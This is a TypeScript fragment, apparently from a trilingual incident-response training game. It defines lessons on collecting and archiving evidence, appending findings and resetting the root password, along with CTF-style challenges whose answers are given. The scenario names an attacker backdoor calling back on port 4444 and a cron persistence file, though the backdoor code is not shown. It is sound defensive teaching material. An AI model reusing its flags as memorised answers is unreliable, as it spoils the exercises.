    t('Hamma dalilni bitta papkaga yiğasiz, asli joyida qoladi.', 'Gather evidence into one folder while the originals stay put.', 'Собираем улики в одну папку, оригиналы остаются.'),
    t('Tozalaşni boşlaşdan oldin.', 'Before you start cleaning up.', 'До начала очистки.'),
    t('evidence papkasini yaratib, auth.log nusxasini unga qöying.', 'Create evidence and copy auth.log into it.', 'Создайте evidence и скопируйте туда auth.log.'), scene, (s) => !!text(s, 'evidence/auth.log') && !!text(s, 'auth.log')),
  lesson('archive', 'reporting', 'tar -czf', 'pack the evidence', 'tar -czf evidence.tar.gz evidence',
    t('tar papkani bitta siqilgan faylga yiğadi — yuboriş va saqlaş qulay.', 'tar packs a folder into one compressed file, easy to send and store.', 'tar упаковывает папку в один сжатый файл.'),
    t('Dalilni boşqa mutaxassisga topşirişda.', 'When handing evidence to another specialist.', 'При передаче улик другому специалисту.'),
    t('evidence papkasini evidence.tar.gz ga arxivlang.', 'Archive evidence into evidence.tar.gz.', 'Заархивируйте evidence в evidence.tar.gz.'), { ...scene, evidence: { 'auth.log': 'Dec 05 10:11 sshd: Accepted password for root\n' } }, (s) => !!node(s, 'evidence.tar.gz')),
  lesson('append', 'reporting', '>>', 'add to the report', 'echo "Backdoor port: 4444" >> report.txt',
    t('>> eski matnni öçirmay, oxiriga yangi qator qöşadi.', '>> adds a line at the end without erasing the rest.', '>> добавляет строку в конец, не стирая старое.'),
    t('Tekşiruv davomida topilmalarni yozib borişda.', 'To log findings as you go.', 'Чтобы записывать находки по ходу.'),
    t('report.txt oxiriga 4444 porti haqida qator qöşing.', 'Append a line about port 4444 to report.txt.', 'Допишите в report.txt строку о порте 4444.'), { ...scene, 'report.txt': 'Incident report\n' }, (s) => { const r = text(s, 'report.txt'); return !!r && r.includes('Incident report') && r.includes('4444'); }),
  lesson('lockroot', 'reporting', 'passwd', 'reset the password', 'sudo passwd root',
    t('Hujumçi bilib olgan parol darhol almaştiriladi.', 'A password the attacker knows must be replaced immediately.', 'Известный атакующему пароль меняют немедленно.'),
    t('Tizimni tiklaş bosqiçida.', 'During recovery.', 'На этапе восстановления.'),
    t('root parolini almaştiring.', 'Change the root password.', 'Смените пароль root.'), scene, ran(/^sudo\s+passwd\s+root$/, /updated/)),
];

export const irMoreChallenges: Challenge[] = [
  challenge('c2port', 2, 100, t('Orqa eşik porti', 'The back door port', 'Порт чёрного хода'),
    t('Hujumçi serverdan öziga yaşirin ulaniş qoldirgan.', 'The attacker left a hidden connection back to themselves.', 'Атакующий оставил скрытое соединение к себе.'),
    t('U qaysi portga ulanadi? submit CT{port}', 'Which port does it connect to? submit CT{port}', 'К какому порту он подключается? submit CT{порт}'),
    scene, code('cat backdoor.sh'), flag('4444')),
  challenge('closeout', 3, 150, t('Işni yopiş', 'Closing the case', 'Закрытие дела'),
    t('Dalil yiğildi, endi serverni tozalaş vaqti.', 'The evidence is collected; time to clean the server.', 'Улики собраны, пора чистить сервер.'),
    t('backdoor.sh va cron.d/update ni öçiring, 198.51.100.77 ni bloklang. cron.d/backup qolsin.', 'Delete backdoor.sh and cron.d/update, block 198.51.100.77. Keep cron.d/backup.', 'Удалите backdoor.sh и cron.d/update, заблокируйте 198.51.100.77. cron.d/backup оставьте.'),
    scene, code('rm ... ; sudo ufw deny from <IP>'), (s) => !node(s, 'backdoor.sh') && !node(s, 'cron.d/update') && !!node(s, 'cron.d/backup') && s.firewall.rules.includes('198.51.100.77 DENY')),
];
